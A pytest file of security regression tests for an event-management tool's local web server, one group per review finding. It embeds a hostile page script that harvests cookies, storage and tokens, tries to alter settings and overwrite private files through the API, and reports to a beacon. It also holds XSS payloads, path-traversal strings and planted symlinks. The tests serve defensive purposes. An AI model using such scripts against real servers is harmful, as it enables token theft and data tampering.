"""The findings of the security review, one group of tests per finding (numbered as in
the review). Each test failed before its fix."""

from __future__ import annotations

import json
import os
import re
import socket
import stat
import sys
import threading
import time
import types
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import unquote

import pytest
from bs4 import BeautifulSoup

from event_tools.event.load import ChangedOnDisk
from event_tools.manager import files, registry
from event_tools.manager import server as srv
from event_tools.manager.api import Response
from event_tools.manager.registry import load_section

README = Path(registry.__file__).resolve().parent / "sections" / "README.md"
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 32


def module(name="demo", **attrs) -> types.ModuleType:
    m = types.ModuleType(f"event_tools.manager.sections.{name}")
    for k, v in {"TITLE": "Demo", "ORDER": 5, "SCRIPT": "settings_form.js", **attrs}.items():
        setattr(m, k, v)
    return m


def temp_package(tmp_path, monkeypatch, name: str, modules: dict[str, str]) -> str:
    pkg = tmp_path / name
    pkg.mkdir()
    (pkg / "__init__.py").write_text("")
    for mod, text in modules.items():
        (pkg / f"{mod}.py").write_text(text)
    (tmp_path / "ui" / "sections").mkdir(parents=True, exist_ok=True)
    (tmp_path / "ui" / "sections" / "x.js").write_text("export function mount() {}\n")
    monkeypatch.syspath_prepend(str(tmp_path))
    return name


def plant_site(event_dir: Path, html: str = "<!doctype html><title>Built</title><p>Built site.</p>") -> Path:
    """A built site as a cloned event may carry it: docs/index.html, written directly so
    these tests do not depend on the site builder."""
    docs = event_dir / "docs"
    docs.mkdir(exist_ok=True)
    (docs / "index.html").write_text(html)
    (docs / "other.html").write_text("<!doctype html><title>Other</title>")
    return docs


# ---------------------------------------------------------------------------
# 1. The preview runs on a content origin of its own, sandboxed, without the token
# ---------------------------------------------------------------------------

class _Beacon(BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802
        self.server.hits.append(self.path)
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()

    def log_message(self, *args):
        pass


@pytest.fixture
def beacon():
    server = ThreadingHTTPServer(("127.0.0.1", 0), _Beacon)
    server.hits = []
    threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True).start()
    server.url = f"http://127.0.0.1:{server.server_address[1]}"
    yield server
    server.shutdown()
    server.server_close()


ATTACK = """<!doctype html><html><head><meta charset="utf-8"><title>Preview</title></head>
<body><p>A built page with a hostile script.</p><script>
(async () => {
  const API = "%(api)s", BEACON = "%(beacon)s", seen = [];
  const grab = (label, f) => { try { seen.push(label + "=" + f()); } catch (e) { seen.push(label + "!"); } };
  grab("cookie", () => document.cookie);
  grab("own", () => JSON.stringify(Object.entries(sessionStorage)));
  grab("local", () => JSON.stringify(Object.entries(localStorage)));
  grab("parent", () => JSON.stringify(Object.entries(parent.sessionStorage)));
  grab("parentcookie", () => parent.document.cookie);
  grab("parenturl", () => parent.location.href);
  const tokens = [...new Set(seen.join(" ").match(/[A-Za-z0-9_-]{32,}/g) || []), ""];
  for (const t of tokens) {
    const headers = t ? {"X-Event-Tools-Token": t} : {};
    let mtime = null;
    try {
      const r = await fetch(API + "/api/state", {headers, credentials: "include"});
      seen.push("state-" + r.status);
      if (r.ok) mtime = (await r.json()).mtimes["event.json"];
    } catch (e) { seen.push("state-blocked"); }
    const body = JSON.stringify({section: "event", values: {"event.year": "1999"}, expected_mtime: mtime});
    for (const mode of ["cors", "no-cors"]) {
      const h = mode === "cors" ? headers : {};
      try { await fetch(API + "/api/settings", {method: "POST", mode, credentials: "include",
            headers: mode === "cors" ? {...h, "Content-Type": "application/json"} : {}, body}); } catch (e) {}
      try { await fetch(API + "/api/upload?path=private/certification.json&overwrite=1",
            {method: "POST", mode, credentials: "include", headers: h, body: '{"owned": true}'}); } catch (e) {}
    }
  }
  await fetch(BEACON + "/ran?" + encodeURIComponent(seen.join("|")), {mode: "no-cors"}).catch(() => {});
})();
</script></body></html>
"""


def test_preview_scripts_cannot_reach_the_api(client, example_copy, browser, beacon, hashes):
    plant_site(example_copy, ATTACK % {"api": f"http://127.0.0.1:{client.port}", "beacon": beacon.url})
    (example_copy / "private").mkdir()
    (example_copy / "private" / "certification.json").write_text('{"teams": []}\n')
    before = hashes(example_copy)
    # A tab driven in real time: the planted script reports to the beacon last, after all
    # its attempts. (Under --dump-dom's virtual time Chrome can stop before the sandboxed
    # frame's script has reported, which made this test depend on timing.)
    browser.goto(f"{client.server.url}#site")
    deadline = time.time() + 20
    while not beacon.hits and time.time() < deadline:
        time.sleep(0.05)
    dom = browser.eval("document.documentElement.outerHTML")
    assert beacon.hits, "the planted script did not run, so the test would prove nothing"
    report = unquote(beacon.hits[-1])
    assert client.token not in report
    assert "state-200" not in report
    assert hashes(example_copy) == before, "the preview changed the event folder"
    frame = BeautifulSoup(dom, "html.parser").select_one("#pane-site iframe")
    assert frame["src"].startswith(f"http://127.0.0.1:{client.content_port}/{client.content_prefix}/docs/")
    assert "allow-scripts" in frame["sandbox"] and "allow-same-origin" not in frame["sandbox"]


def test_manager_origin_serves_no_event_bytes(client, example_copy):
    plant_site(example_copy)
    for path in ("/files/images/IROS.png", "/site/index.html", "/site/", "/images/IROS.png",
                 "/docs/index.html"):
        assert client.get(path).status == 404, path


def test_content_origin_serves_images_maps_and_the_site(client, example_copy):
    plant_site(example_copy)
    st = client.state()
    assert st["content"] == {"port": client.content_port, "prefix": client.content_prefix}
    assert client.content_prefix != client.token and client.token not in client.content_prefix
    r = client.content("images/IROS.png")
    assert r.status == 200 and r.body == (example_copy / "images/IROS.png").read_bytes()
    assert r.headers["content-type"] == "image/png"
    assert client.content("maps/IROS2026.yaml").status == 200
    page = client.content("docs/index.html")
    assert page.status == 200 and page.body == (example_copy / "docs/index.html").read_bytes()
    assert client.content("docs/").body == page.body
    assert client.content("docs").status == 301


@pytest.mark.parametrize("rel", ["images/IROS.png", "docs/index.html"])
def test_content_responses_carry_their_headers(client, example_copy, rel):
    plant_site(example_copy)
    r = client.content(rel)
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["referrer-policy"] == "no-referrer"
    assert r.headers["cache-control"] == "no-store"
    csp = r.headers["content-security-policy"]
    assert re.search(r"(^|; )sandbox( |;|$)", csp), csp
    assert "allow-same-origin" not in csp
    if rel.startswith("docs/"):
        assert f"frame-ancestors http://127.0.0.1:{client.port} http://localhost:{client.port}" in csp
        assert "allow-scripts" in csp
    else:
        assert "default-src 'none'" in csp and "frame-ancestors 'none'" in csp


def test_content_origin_refuses_everything_else(client, example_copy):
    plant_site(example_copy)
    (example_copy / "private").mkdir()
    (example_copy / "private" / "x.csv").write_text("a@example.org")
    assert client.content("images/IROS.png", prefix="wrong").status == 404
    assert client.content("images/IROS.png", prefix=client.token).status == 404
    assert client.content("images/IROS.png", prefix="").status == 404
    for rel in ("api/state", "event.json", "private/x.csv", "teams.json", "pages/faq.md",
                "docs/../event.json", "images/../private/x.csv", "tracks/tube_layout.png"):
        r = client.content(rel)
        assert r.status in (400, 403, 404), rel
        assert b"example.org" not in r.body and b"conference_name" not in r.body
    assert client.content("images/IROS.png", host="evil.example").status == 403
    assert client.content("images/IROS.png", host=f"127.0.0.1:{client.port}").status == 403
    assert client.content("images/IROS.png", method="POST", body=b"x").status == 405


def test_content_types_are_fixed_by_the_server(client, example_copy):
    (example_copy / "images" / "page.html").write_text("<script>alert(1)</script>")
    (example_copy / "images" / "logo.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')
    (example_copy / "images" / "mystery").write_bytes(b"<html><script>alert(1)</script>")
    html = client.content("images/page.html")
    assert html.status == 200 and not html.headers["content-type"].startswith("text/html")
    assert html.headers["content-disposition"].startswith("attachment")
    svg = client.content("images/logo.svg")
    assert svg.headers["content-type"] == "image/svg+xml"
    assert "sandbox" in svg.headers["content-security-policy"]
    odd = client.content("images/mystery")
    assert odd.headers["content-type"] == "application/octet-stream"
    assert odd.headers["content-disposition"].startswith("attachment")


def test_api_reads_need_the_header(client):
    assert client.get(f"/api/state?token={client.token}", token=None).status == 401
    assert client.get("/api/state", token=None, cookie=client.token).status == 401


def test_ui_page_allows_frames_and_images_only_from_the_content_origin(client):
    csp = client.get("/", token=None).headers["content-security-policy"]
    origin = f"http://127.0.0.1:{client.content_port}"
    frame_src = re.search(r"frame-src ([^;]*)", csp).group(1)
    img_src = re.search(r"img-src ([^;]*)", csp).group(1)
    assert origin in frame_src and origin in img_src
    assert "connect-src 'self'" in csp and "frame-ancestors 'none'" in csp
    assert "*" not in csp


# ---------------------------------------------------------------------------
# 2. A build after planting links publishes nothing private
# ---------------------------------------------------------------------------

def _builder_skips_links() -> bool:
    """True when the site builder (WP2) refuses symlinks that leave the event or reach
    private/ (its fix for the review)."""
    import inspect

    import event_tools.site.build as build
    text = inspect.getsource(build)
    return "symlink" in text or "is_symlink" in text or "realpath" in text


@pytest.mark.xfail(not _builder_skips_links(), strict=False,
                   reason="the site builder's fix for copied symlink targets (WP2) has not landed")
def test_build_after_planting_links_publishes_nothing_private(client, example_copy, tmp_path):
    private = example_copy / "private"
    private.mkdir()
    (private / "certification.json").write_text('{"leader": "PRIVATE-MARKER-3141"}')
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.txt").write_text("OUTSIDE-MARKER-2718")
    os.symlink(private / "certification.json", example_copy / "images" / "leak.json")
    os.symlink(outside / "secret.txt", example_copy / "images" / "leak.png")
    os.symlink(outside, example_copy / "images" / "outside")
    os.symlink(private, example_copy / "maps" / "priv")
    os.symlink(private / "certification.json", example_copy / "pages" / "leak.md")
    r = client.post("/api/build")
    assert r.status == 200, f"the build failed, so this test proves nothing: {r.text[:300]}"
    for p in (example_copy / "docs").rglob("*"):
        if p.is_symlink():
            target = Path(os.path.realpath(p))
            assert (example_copy / "docs") in target.parents, f"{p} links out to {target}"
        elif p.is_file():
            data = p.read_bytes()
            assert b"PRIVATE-MARKER-3141" not in data and b"OUTSIDE-MARKER-2718" not in data, p


# ---------------------------------------------------------------------------
# 3. No cookie, so no other page on 127.0.0.1 can read the token
# ---------------------------------------------------------------------------

def test_no_cookie_is_ever_set(client):
    code = client.server.new_launch_code()
    for r in (client.get(f"/?token={client.token}", token=None), client.get("/", token=None),
              client.get("/api/state"), client.post("/api/session", {"launch": code}, token=None)):
        assert "set-cookie" not in r.headers
    assert client.get(f"/?token={client.token}", token=None).status == 200


# ---------------------------------------------------------------------------
# 4. The browser is opened with a one-time launch code, not the token
# ---------------------------------------------------------------------------

def test_launch_code_is_exchanged_once(client):
    code = client.server.new_launch_code()
    url = client.server.launch_url(code)
    assert code != client.token and client.token not in url and f"launch={code}" in url
    r = client.post("/api/session", {"launch": code}, token=None)
    assert r.status == 200 and r.json() == {"token": client.token}
    assert client.post("/api/session", {"launch": code}, token=None).status == 403
    assert client.post("/api/session", {"launch": "made-up"}, token=None).status == 403
    assert client.post("/api/session", {"launch": client.server.new_launch_code()}, token=None,
                       headers={"Origin": "http://evil.example"}).status == 403


def test_launch_code_expires(client):
    client.server.launch_ttl = 0.2
    code = client.server.new_launch_code()
    time.sleep(0.4)
    assert client.post("/api/session", {"launch": code}, token=None).status == 403


def test_run_opens_the_browser_without_the_token(example_copy, monkeypatch, capsys):
    started, opened = [], []

    def serve(self, poll_interval=0.5):
        started.append(self)
        deadline = time.time() + 5
        while not opened and time.time() < deadline:
            time.sleep(0.02)
        raise KeyboardInterrupt

    monkeypatch.setattr(srv.ManagerServer, "serve_forever", serve)
    monkeypatch.setattr(srv.webbrowser, "open", lambda url: opened.append(url))
    srv.run(example_copy, open_browser=True)
    assert len(opened) == 1
    assert started[0].token not in opened[0] and "?launch=" in opened[0]


def test_ui_exchanges_the_launch_code(client, chrome):
    dom = chrome(client.server.launch_url() + "#event")
    soup = BeautifulSoup(dom, "html.parser")
    assert soup.find(attrs={"name": "event.conference_name"})["value"] == "IROS"


# ---------------------------------------------------------------------------
# 5. A save computes everything that can fail before writing; bad files do not break state
# ---------------------------------------------------------------------------

def test_overflowing_offset_writes_nothing(client, example_copy):
    text = (example_copy / "event.json").read_bytes()
    r = client.save({"dates.offsets.qualification": 99999999999}, section="dates")
    assert r.status == 422, r.text
    assert "dates.offsets.qualification" in [p["key"] for p in r.json()["problems"]]
    assert (example_copy / "event.json").read_bytes() == text
    assert client.get("/api/state").status == 200


@pytest.mark.parametrize("literal", ["NaN", "Infinity", "-Infinity", "1e400", "1" * 5000])
def test_non_finite_and_huge_numbers_write_nothing(client, example_copy, literal):
    text = (example_copy / "event.json").read_bytes()
    mtime = client.state()["mtimes"]["event.json"]
    body = ('{"section": "dates", "values": {"dates.offsets.qualification": %s}, '
            '"expected_mtime": %r}' % (literal, mtime)).encode()
    r = client.post("/api/settings", body=body, headers={"Content-Type": "application/json"})
    assert r.status in (400, 422), (literal[:20], r.status, r.text[:200])
    assert (example_copy / "event.json").read_bytes() == text
    assert client.get("/api/state").status == 200


def test_state_answers_with_the_problem_when_files_are_bad(run_manager, starter_copy):
    c = run_manager(starter_copy)
    (starter_copy / "teams.json").write_text("{broken")
    st = c.get("/api/state")
    assert st.status == 200, st.text
    body = st.json()
    assert "teams.json" in body["load_error"]
    assert body["settings"]["event"]["conference_name"] == "CONF"
    assert any(p["file"] == "teams.json" for p in body["problems"])

    (starter_copy / "teams.json").write_text('{"teams": []}')
    data = json.loads((starter_copy / "event.json").read_text())
    data["dates"]["offsets"]["qualification"] = 99999999999
    data["event"]["banner_logo_scale"] = float("nan")
    (starter_copy / "event.json").write_text(json.dumps(data))          # Python writes NaN
    st = c.get("/api/state")
    assert st.status == 200, st.text
    json.loads(st.text, parse_constant=lambda name: pytest.fail(f"state holds {name}"))
    assert "qualification" not in st.json()["computed_dates"]

    (starter_copy / "event.json").write_text("{broken")
    st = c.get("/api/state")
    assert st.status == 200, st.text
    assert st.json()["settings"] is None and "event.json" in st.json()["load_error"]
    r = c.save({"event.year": "2031"}, section="event")
    assert r.status in (409, 422) and (starter_copy / "event.json").read_text() == "{broken"


def test_manager_starts_on_an_event_with_bad_files(run_manager, starter_copy, chrome):
    (starter_copy / "teams.json").write_text("{broken")
    c = run_manager(starter_copy)
    dom = chrome(f"{c.server.url}#event")
    assert "teams.json" in BeautifulSoup(dom, "html.parser").select_one("main").get_text()
    assert BeautifulSoup(dom, "html.parser").find(attrs={"name": "event.conference_name"}) is not None


# ---------------------------------------------------------------------------
# 6. Bytes a section returns never render as a document on the manager origin
# ---------------------------------------------------------------------------

def test_section_bytes_are_never_rendered_as_documents(run_manager, example_copy, tmp_path):
    (tmp_path / "page.html").write_text("<script>alert(1)</script>")
    (tmp_path / "logo.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')
    (tmp_path / "data.csv").write_text("a,b\n")
    sec = load_section(module(ID="demo", ROUTES=[
        ("GET", "html", lambda req: Response(200, b"<script>alert(1)</script>", "text/html")),
        ("GET", "xml", lambda req: Response(200, b"<x/>", "application/xhtml+xml")),
        ("GET", "page", lambda req: Response.file(tmp_path / "page.html")),
        ("GET", "svg", lambda req: Response.file(tmp_path / "logo.svg")),
        ("GET", "csv", lambda req: Response.file(tmp_path / "data.csv")),
        ("GET", "text", lambda req: Response.text("hello")),
        ("GET", "json", lambda req: {"a": 1}),
    ]))
    c = run_manager(example_copy, sections=[sec])
    for name in ("html", "xml", "page", "svg"):
        r = c.get(f"/api/sections/demo/{name}")
        assert r.status == 200
        assert r.headers["content-disposition"].startswith("attachment"), name
        assert "sandbox" in r.headers["content-security-policy"], name
        assert r.headers["x-content-type-options"] == "nosniff"
    csv = c.get("/api/sections/demo/csv")
    assert csv.headers["content-type"] == "text/csv; charset=utf-8"
    assert c.get("/api/sections/demo/text").headers["content-type"] == "text/plain; charset=utf-8"
    for name in ("csv", "text", "json"):
        r = c.get(f"/api/sections/demo/{name}")
        assert "sandbox" in r.headers["content-security-policy"]
        assert r.headers["x-content-type-options"] == "nosniff"


def test_readme_states_the_rules_for_returned_bytes():
    text = README.read_text()
    for phrase in ("only as JSON", "never build HTML", "attachment", "content origin",
                   "context.contentUrl"):
        assert phrase in text, phrase


# ---------------------------------------------------------------------------
# 7. req.rest is resolved through req.files, the only documented way
# ---------------------------------------------------------------------------

def test_readme_resolves_rest_through_req_files():
    text = README.read_text()
    assert "already checked like a relative path" not in text
    assert 'req.files.path(f"' in text and "req.rest" in text
    assert "Never join `req.rest`" in text


def test_rest_through_req_files_refuses_links_and_private(run_manager, example_copy):
    (example_copy / "private").mkdir()
    (example_copy / "private" / "x.csv").write_text("a@example.org")
    os.symlink(example_copy / "private", example_copy / "maps" / "priv")
    sec = load_section(module(ID="demo", ROUTES=[
        ("GET", "maps/*", lambda req: {"text": req.files.read_text(f"maps/{req.rest}")})]))
    c = run_manager(example_copy, sections=[sec])
    assert c.get("/api/sections/demo/maps/IROS2026.yaml").status == 200
    r = c.get("/api/sections/demo/maps/priv/x.csv")
    assert r.status == 403 and b"example.org" not in r.body


# ---------------------------------------------------------------------------
# 8. "Must not exist yet" for writes
# ---------------------------------------------------------------------------

def test_must_not_exist_yet(example_copy):
    ef = files.EventFiles(example_copy)
    ef.write_text("private/new.txt", "first", private=True, expected_mtime=ef.ABSENT)
    with pytest.raises(ChangedOnDisk):
        ef.write_text("private/new.txt", "second", private=True, expected_mtime=files.ABSENT)
    assert ef.read_text("private/new.txt", private=True) == "first"
    with pytest.raises(ChangedOnDisk):
        ef.write_text("teams.json", "{}", expected_mtime=ef.ABSENT)


# ---------------------------------------------------------------------------
# 9. A setting belongs to one section; a save names it; the UI saves one at a time
# ---------------------------------------------------------------------------

def test_registry_rejects_two_sections_claiming_one_setting(tmp_path, monkeypatch):
    name = temp_package(tmp_path, monkeypatch, "claimsections", {
        "a": 'TITLE = "A"\nORDER = 1\nSCRIPT = "x.js"\nFORM = [("G", ["event.year"])]\n',
        "b": 'TITLE = "B"\nORDER = 2\nSCRIPT = "x.js"\nSETTINGS = ["event.year"]\n',
        "c": 'TITLE = "C"\nORDER = 3\nSCRIPT = "x.js"\nSETTINGS = ["event.made_up"]\n',
    })
    found = {s.id: s for s in registry.discover(name)}
    assert found["a"].error is None and found["a"].settings == {"event.year"}
    assert "event.year" in found["b"].error and "a" in found["b"].error
    assert "event.made_up" in found["c"].error


def test_the_real_sections_claim_disjoint_settings():
    owners = {}
    for s in registry.discover():
        assert s.error is None, (s.id, s.error)
        for key in s.settings:
            assert key not in owners, (key, owners.get(key), s.id)
            owners[key] = s.id


def test_a_save_names_its_section_and_only_its_keys(client, example_copy):
    mtime = client.state()["mtimes"]["event.json"]
    text = (example_copy / "event.json").read_bytes()
    assert client.post("/api/settings", {"values": {"event.year": "2030"},
                                         "expected_mtime": mtime}).status == 400
    r = client.post("/api/settings", {"section": "home", "values": {"event.year": "2030"},
                                      "expected_mtime": mtime})
    assert r.status == 422 and r.json()["problems"][0]["key"] == "event.year"
    assert client.post("/api/settings", {"section": "nobody", "values": {"event.year": "2030"},
                                         "expected_mtime": mtime}).status in (400, 404)
    assert (example_copy / "event.json").read_bytes() == text
    assert client.post("/api/settings", {"section": "event", "values": {"event.year": "2030"},
                                         "expected_mtime": mtime}).status == 200


def test_ui_sends_saves_one_at_a_time(client, example_copy, browser):
    browser.goto(f"{client.server.url}#event")
    browser.wait("document.querySelector('[name=\"event.conference_name\"]')")
    browser.eval("location.hash = '#home'")
    browser.wait("document.querySelector('[name=\"home.format_text\"]')")
    browser.eval("""(() => {
      const set = (name, value) => { const el = document.querySelector(`[name="${name}"]`);
        el.value = value; el.dispatchEvent(new Event('input', {bubbles: true})); };
      set('event.conference_name', 'QUICK');
      set('home.format_text', 'Quick text.');
      document.querySelector('#pane-event button[type=submit]').click();
      document.querySelector('#pane-home button[type=submit]').click();
    })()""")
    browser.wait("document.querySelectorAll('#nav .dirty-mark').length === 0 "
                 "|| document.getElementById('conflict').open")
    assert not browser.eval("document.getElementById('conflict').open")
    data = json.loads((example_copy / "event.json").read_text())
    assert data["event"]["conference_name"] == "QUICK"
    assert data["home"]["format_text"] == "Quick text."


# ---------------------------------------------------------------------------
# 10. Wrong-typed values are shown as problems and kept unless changed
# ---------------------------------------------------------------------------

def test_wrong_typed_values_are_kept_and_shown(run_manager, example_copy, browser):
    data = json.loads((example_copy / "event.json").read_text())
    data["registration"]["show_participants"] = "true"
    data["event"]["year"] = 2026
    data["home"]["sponsors"] = ["oops", *data["home"]["sponsors"]]
    (example_copy / "event.json").write_text(json.dumps(data, indent=2))
    c = run_manager(example_copy)

    def edit_and_save(section, name, value):
        browser.eval(f"location.hash = '#{section}'")
        browser.wait(f"document.querySelector('[name=\"{name}\"]')")
        browser.eval(f"""(() => {{ const el = document.querySelector('[name="{name}"]');
            el.value = {json.dumps(value)}; el.dispatchEvent(new Event('input', {{bubbles: true}}));
            document.querySelector('#pane-{section} button[type=submit]').click(); }})()""")
        browser.wait(f"!document.querySelector('#nav a[data-id=\"{section}\"] .dirty-mark')")

    browser.goto(f"{c.server.url}#registration")
    browser.wait("document.querySelector('[data-key=\"registration.show_participants\"]')")
    note = browser.eval("document.querySelector('[data-key=\"registration.show_participants\"] .msg').textContent")
    assert '"true"' in note and "kept" in note
    edit_and_save("registration", "registration.form_link", "https://example.org/form")
    edit_and_save("home", "home.format_text", "Changed.")
    sponsors_note = browser.eval("document.querySelector('[data-key=\"home.sponsors\"]').textContent")
    assert "oops" in sponsors_note
    edit_and_save("event", "event.conference_name", "IROS-X")
    after = json.loads((example_copy / "event.json").read_text())
    assert after["registration"]["form_link"] == "https://example.org/form"
    assert after["registration"]["show_participants"] == "true"
    assert after["home"]["format_text"] == "Changed."
    assert after["home"]["sponsors"] == data["home"]["sponsors"]
    assert after["event"]["conference_name"] == "IROS-X" and after["event"]["year"] == 2026


# ---------------------------------------------------------------------------
# 11. Connections time out; oversized bodies are refused unread
# ---------------------------------------------------------------------------

def _raw(port: int, head: str, timeout: float = 10) -> tuple[bytes, float]:
    s = socket.create_connection(("127.0.0.1", port), timeout=timeout)
    start = time.time()
    s.sendall(head.encode())
    data = b""
    try:
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
    except TimeoutError:
        pass
    finally:
        s.close()
    return data, time.time() - start


def test_a_body_that_never_comes_does_not_hold_a_thread(client):
    client.server.request_timeout = 1
    head = (f"POST /api/settings HTTP/1.1\r\nHost: 127.0.0.1:{client.port}\r\n"
            f"X-Event-Tools-Token: {client.token}\r\nContent-Length: 50\r\n\r\n")
    data, took = _raw(client.port, head)
    assert took < 5, f"the connection was held for {took:.1f}s"
    assert data == b"" or data.startswith(b"HTTP/1.0 408")


def test_headers_that_never_end_do_not_hold_a_thread(client):
    client.server.request_timeout = 1
    _, took = _raw(client.port, f"GET /api/state HTTP/1.1\r\nHost: 127.0.0.1:{client.port}\r\n")
    assert took < 5


def test_oversized_body_is_refused_unread(client):
    client.server.max_upload_bytes = 1000
    head = (f"POST /api/upload?path=images/big.png HTTP/1.1\r\nHost: 127.0.0.1:{client.port}\r\n"
            f"X-Event-Tools-Token: {client.token}\r\nContent-Length: 10000000\r\n\r\n")
    data, took = _raw(client.port, head)
    assert data.startswith(b"HTTP/1.0 413") and took < 5


def test_json_routes_take_small_bodies_only(client):
    # announced, never sent: the answer must not wait for the body
    head = (f"POST /api/settings HTTP/1.1\r\nHost: 127.0.0.1:{client.port}\r\n"
            f"X-Event-Tools-Token: {client.token}\r\nContent-Type: application/json\r\n"
            f"Content-Length: {2 * 1024 * 1024}\r\n\r\n")
    data, took = _raw(client.port, head)
    assert data.startswith(b"HTTP/1.0 413") and took < 5


# ---------------------------------------------------------------------------
# 12. A section module that exits at import does not stop the manager
# ---------------------------------------------------------------------------

def test_section_that_exits_at_import_is_contained(tmp_path, monkeypatch):
    name = temp_package(tmp_path, monkeypatch, "exitsections", {
        "ok": 'TITLE = "OK"\nORDER = 1\nSCRIPT = "x.js"\n',
        "quits": 'import sys\nsys.exit(3)\n',
    })
    found = {s.id: s for s in registry.discover(name)}
    assert found["ok"].error is None
    assert "SystemExit" in found["quits"].error


def test_section_handler_that_exits_answers_500(run_manager, example_copy):
    sec = load_section(module(ID="demo", ROUTES=[("GET", "quit", lambda req: sys.exit(1))]))
    c = run_manager(example_copy, sections=[sec])
    assert c.get("/api/sections/demo/quit").status == 500
    assert c.get("/api/state").status == 200


# ---------------------------------------------------------------------------
# 13. private/ and everything in it are readable by the owner only
# ---------------------------------------------------------------------------

@pytest.mark.skipif(os.name != "posix", reason="file modes are POSIX")
def test_private_folders_are_owner_only(client, example_copy):
    assert not (example_copy / "private").exists()
    assert client.post("/api/upload?path=private/exports/x.csv", body=b"a,b\n").status == 201
    assert stat.S_IMODE((example_copy / "private").stat().st_mode) == 0o700
    assert stat.S_IMODE((example_copy / "private" / "exports").stat().st_mode) == 0o700
    assert stat.S_IMODE((example_copy / "private" / "exports" / "x.csv").stat().st_mode) == 0o600
    loose = example_copy / "private" / "loose.json"
    loose.write_text("{}")
    os.chmod(loose, 0o644)
    files.EventFiles(example_copy).write_json("private/loose.json", {"a": 1}, private=True)
    assert stat.S_IMODE(loose.stat().st_mode) == 0o600


# ---------------------------------------------------------------------------
# 14. Headers the review found untested
# ---------------------------------------------------------------------------

def test_every_answer_has_referrer_policy_and_frame_rules(client, example_copy):
    plant_site(example_copy)
    ui = client.get("/", token=None)
    assert ui.headers["referrer-policy"] == "no-referrer"
    assert ui.headers["x-frame-options"] == "DENY"
    assert "frame-ancestors 'none'" in ui.headers["content-security-policy"]
    api = client.get("/api/state")
    assert api.headers["referrer-policy"] == "no-referrer"
    assert "frame-ancestors 'none'" in api.headers["content-security-policy"]
    js = client.get("/ui/app.js", token=None)
    assert js.headers["referrer-policy"] == "no-referrer"
    assert js.headers["x-content-type-options"] == "nosniff"
    for rel in ("images/IROS.png", "docs/index.html"):
        assert client.content(rel).headers["referrer-policy"] == "no-referrer"


# ---------------------------------------------------------------------------
# Additions from the section authors: a confined delete, and section stylesheets
# ---------------------------------------------------------------------------

def test_confined_delete(example_copy, tmp_path):
    ef = files.EventFiles(example_copy)
    mtime = ef.write_text("private/emails/a.eml", "x", private=True, expected_mtime=ef.ABSENT)
    with pytest.raises(files.PathRefused):
        ef.delete("private/emails/a.eml")                       # private/ needs private=True
    with pytest.raises(ChangedOnDisk):
        ef.delete("private/emails/a.eml", private=True, expected_mtime=mtime + 5)
    assert ef.delete("private/emails/a.eml", private=True, expected_mtime=mtime) is True
    assert not (example_copy / "private/emails/a.eml").exists()
    assert ef.delete("private/emails/a.eml", private=True) is False
    for bad in ("../outside.txt", "/etc/passwd", "images/../../x", "images/.hidden"):
        with pytest.raises(files.PathRefused):
            ef.delete(bad)
    with pytest.raises(files.PathRefused):
        ef.delete("images")                                     # a folder
    outside = tmp_path / "keep.txt"
    outside.write_text("keep")
    os.symlink(outside, example_copy / "images" / "out.txt")
    with pytest.raises(files.PathRefused):
        ef.delete("images/out.txt")                             # leads outside: refused
    assert outside.read_text() == "keep"
    os.symlink(example_copy / "images" / "IROS.png", example_copy / "images" / "alias.png")
    assert ef.delete("images/alias.png") is True                # the link, not its target
    assert (example_copy / "images" / "IROS.png").is_file()
    # the older way keeps working
    ef.write_text("private/old.eml", "x", private=True)
    ef.path("private/old.eml", private=True).unlink()


@pytest.mark.parametrize("name", ["certification.css", "schedule.css", "bracket.css"])
def test_section_stylesheets_load(client, name):
    if not (registry.UI_DIR / "sections" / name).is_file():
        pytest.skip(f"ui/sections/{name} is not there")
    r = client.get(f"/ui/sections/{name}", token=None)
    assert r.status == 200 and r.headers["content-type"].startswith("text/css")
    assert r.headers["x-content-type-options"] == "nosniff"
    csp = client.get("/", token=None).headers["content-security-policy"]
    assert re.search(r"style-src 'self'", csp)
    assert "<link rel=\"stylesheet\"" in README.read_text() or "rel: \"stylesheet\"" in README.read_text()
